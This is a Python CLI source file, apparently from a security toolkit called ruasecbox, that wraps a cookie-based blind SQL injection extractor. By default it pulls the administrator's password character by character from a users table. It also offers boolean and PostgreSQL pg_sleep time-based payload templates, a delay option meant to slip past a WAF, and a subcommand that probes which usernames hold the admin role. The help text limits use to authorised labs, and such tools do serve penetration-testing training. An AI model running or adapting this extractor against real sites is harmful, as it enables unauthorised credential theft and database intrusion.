# -*- coding: utf-8 -*-
"""CLI subcommands for the ``sqli`` module."""

import argparse
import sys

from ruasecbox.modules.sqli.engine import BlindInjector


def _handle_run(args: argparse.Namespace) -> int:
    """执行一次盲注提取并输出进度。"""
    injector = BlindInjector(
        url=args.url,
        cookie_template=args.cookie_template,
        success_flag=args.success_flag,
        table=args.table,
        column=args.column,
        where_clause=args.where,
        payload_template=args.payload_template,
        mode=args.mode,
        sleep_seconds=args.sleep,
        time_threshold=args.threshold,
        max_length=args.max_length,
        char_min=args.char_min,
        char_max=args.char_max,
        delay=args.delay,
        timeout=args.timeout,
        retries=args.retries,
        proxy=args.proxy,
        verbose=args.verbose,
    )

    def on_progress(stage: str, data: dict) -> None:
        if stage == "length":
            print(f"[*] 目标字段长度：{data['length']}")
        elif stage == "char":
            print(f"    [{data['pos']:>3}] {data['char']}   {data['password']}")

    try:
        result = injector.run(on_progress=on_progress)
    except KeyboardInterrupt:
        print("\n[!] 已中断", file=sys.stderr)
        return 130
    except Exception as exc:  # noqa: BLE001 - CLI 顶层统一兜底
        print(f"[x] {exc}", file=sys.stderr)
        return 1

    print()
    print(f"[+] 提取结果：{result['password']}")
    print(f"[+] 共请求 {result['requests']} 次，失败 {result['errors']} 次")
    return 0


def _handle_names(args: argparse.Namespace) -> int:
    """逐个判定名单里的名字，输出命中的管理员候选。"""
    from ruasecbox.modules.sqli.names import check_names

    if args.names_file:
        try:
            with open(args.names_file, "r", encoding="utf-8-sig") as fh:
                names_text = fh.read()
        except OSError as exc:
            print(f"[x] 读不了名单文件：{exc}", file=sys.stderr)
            return 1
    else:
        names_text = args.names or ""

    if not names_text.strip():
        print("[x] 名单为空", file=sys.stderr)
        return 1

    injector = BlindInjector(
        url=args.url,
        cookie_template=args.cookie_template,
        payload_template=args.payload_template,
        mode=args.mode,
        success_flag=args.success_flag,
        sleep_seconds=args.sleep,
        time_threshold=args.threshold,
        delay=args.delay,
        timeout=args.timeout,
        retries=args.retries,
        proxy=args.proxy,
        verbose=False,
    )

    def on_progress(name: str, hit: bool) -> None:
        print(f"{'[+] 命中' if hit else '[-]     '} {name}")

    try:
        hits = check_names(injector, names_text, args.condition, on_progress)
    except KeyboardInterrupt:
        print("\n[!] 已中断", file=sys.stderr)
        return 130
    except Exception as exc:  # noqa: BLE001
        print(f"[x] {exc}", file=sys.stderr)
        return 1

    print()
    print(f"[+] 命中 {len(hits)} 个：{hits}")
    return 0


def register_subparser(subparsers: argparse._SubParsersAction) -> None:
    """Register ``ruasecbox sqli`` and its child commands."""
    parser = subparsers.add_parser(
        "sqli",
        help="Cookie 型布尔盲注提取（二分法逐字符，仅限授权靶场与自建环境）",
        description=(
            "对授权靶场或自建环境中**注入点位于 Cookie** 的布尔盲注进行二分法逐字符提取。\n"
            "URL 参数注入、请求头注入暂不支持。"
        ),
    )
    sqli_subparsers = parser.add_subparsers(dest="sqli_command", metavar="<子命令>")
    sqli_subparsers.required = True

    run_parser = sqli_subparsers.add_parser("run", help="执行一次盲注提取")
    run_parser.add_argument("--url", required=True, help="带注入点的完整 URL")
    run_parser.add_argument(
        "--cookie-template",
        required=True,
        help=(
            "Cookie 模板：把 F12 里的整条 Cookie 粘进来，在注入位置写 {payload}。"
            "例如 \"TrackingId=abc123{payload}; session=xyz\""
        ),
    )
    run_parser.add_argument(
        "--success-flag",
        default="Welcome back",
        help="判定条件为真时页面应包含的文本（默认: Welcome back）",
    )
    run_parser.add_argument("--table", default="users", help="表名（默认: users）")
    run_parser.add_argument(
        "--column",
        default="password",
        help="要提取的列名（默认: password）",
    )
    run_parser.add_argument(
        "--where",
        default="username='administrator'",
        help="WHERE 条件（默认: username='administrator'）",
    )
    run_parser.add_argument(
        "--payload-template",
        default="' AND ({condition})--;",
        help=(
            "payload 模板：用 {condition} 表示注入条件、{sleep} 表示 sleep 秒数。"
            "例如 PostgreSQL 时间盲注：\"'||(SELECT CASE WHEN ({condition}) "
            "THEN pg_sleep({sleep}) ELSE pg_sleep(0) END)--\""
        ),
    )
    run_parser.add_argument(
        "--mode",
        choices=("boolean", "time"),
        default="boolean",
        help="判据类型：boolean=看页面文本，time=看响应耗时（默认: boolean）",
    )
    run_parser.add_argument(
        "--sleep",
        type=float,
        default=2.0,
        help="时间模式的 sleep 秒数（默认: 2.0）",
    )
    run_parser.add_argument(
        "--threshold",
        type=float,
        default=0.6,
        help="时间模式的判定阈值系数（默认: 0.6）",
    )
    run_parser.add_argument(
        "--max-length",
        type=int,
        default=80,
        help="长度猜解上限（默认: 80）",
    )
    run_parser.add_argument(
        "--char-min",
        type=int,
        default=32,
        help="字符码下限（默认: 32，空格）",
    )
    run_parser.add_argument(
        "--char-max",
        type=int,
        default=126,
        help="字符码上限（默认: 126）",
    )
    run_parser.add_argument(
        "--delay",
        type=float,
        default=0.0,
        help="每次请求间隔秒数，防 WAF 用（默认: 0）",
    )
    run_parser.add_argument(
        "--timeout",
        type=float,
        default=10.0,
        help="单次请求超时秒数（默认: 10.0）",
    )
    run_parser.add_argument(
        "--retries",
        type=int,
        default=2,
        help="网络失败重试次数（默认: 2）",
    )
    run_parser.add_argument(
        "--proxy",
        default="",
        help="代理地址，如 http://127.0.0.1:17890（默认直连）",
    )
    run_parser.add_argument(
        "-v",
        "--verbose",
        action="store_true",
        help="打印每次请求的 payload 与响应",
    )
    run_parser.set_defaults(handler=_handle_run)

    names_parser = sqli_subparsers.add_parser(
        "names",
        help="名单判定：逐个问「他是不是管理员」",
    )
    names_parser.add_argument("--url", required=True, help="目标 URL")
    names_parser.add_argument(
        "--cookie-template",
        required=True,
        help="Cookie 模板（含 {payload}）",
    )
    names_parser.add_argument(
        "--payload-template",
        default="' AND ({condition})--;",
        help="payload 模板（含 {condition}）",
    )
    names_parser.add_argument(
        "--condition",
        default="(SELECT COUNT(*) FROM users WHERE username='{name}' AND role='admin')>0",
        help="管理员判定条件，用 {name} 表示名单里的名字",
    )
    names_parser.add_argument("--names", default="", help="名单，一行一个")
    names_parser.add_argument("--names-file", default="", help="从 UTF-8 文件读名单")
    names_parser.add_argument(
        "--mode",
        choices=("boolean", "time"),
        default="boolean",
        help="判据类型",
    )
    names_parser.add_argument("--sleep", type=float, default=2.0, help="时间模式的 sleep 秒数")
    names_parser.add_argument("--threshold", type=float, default=0.6, help="时间模式的阈值系数")
    names_parser.add_argument("--success-flag", default="Welcome back", help="布尔判据的成功文本")
    names_parser.add_argument("--delay", type=float, default=0.0, help="请求间隔")
    names_parser.add_argument("--timeout", type=float, default=10.0, help="请求超时")
    names_parser.add_argument("--retries", type=int, default=2, help="失败重试次数")
    names_parser.add_argument("--proxy", default="", help="代理地址")
    names_parser.set_defaults(handler=_handle_names)
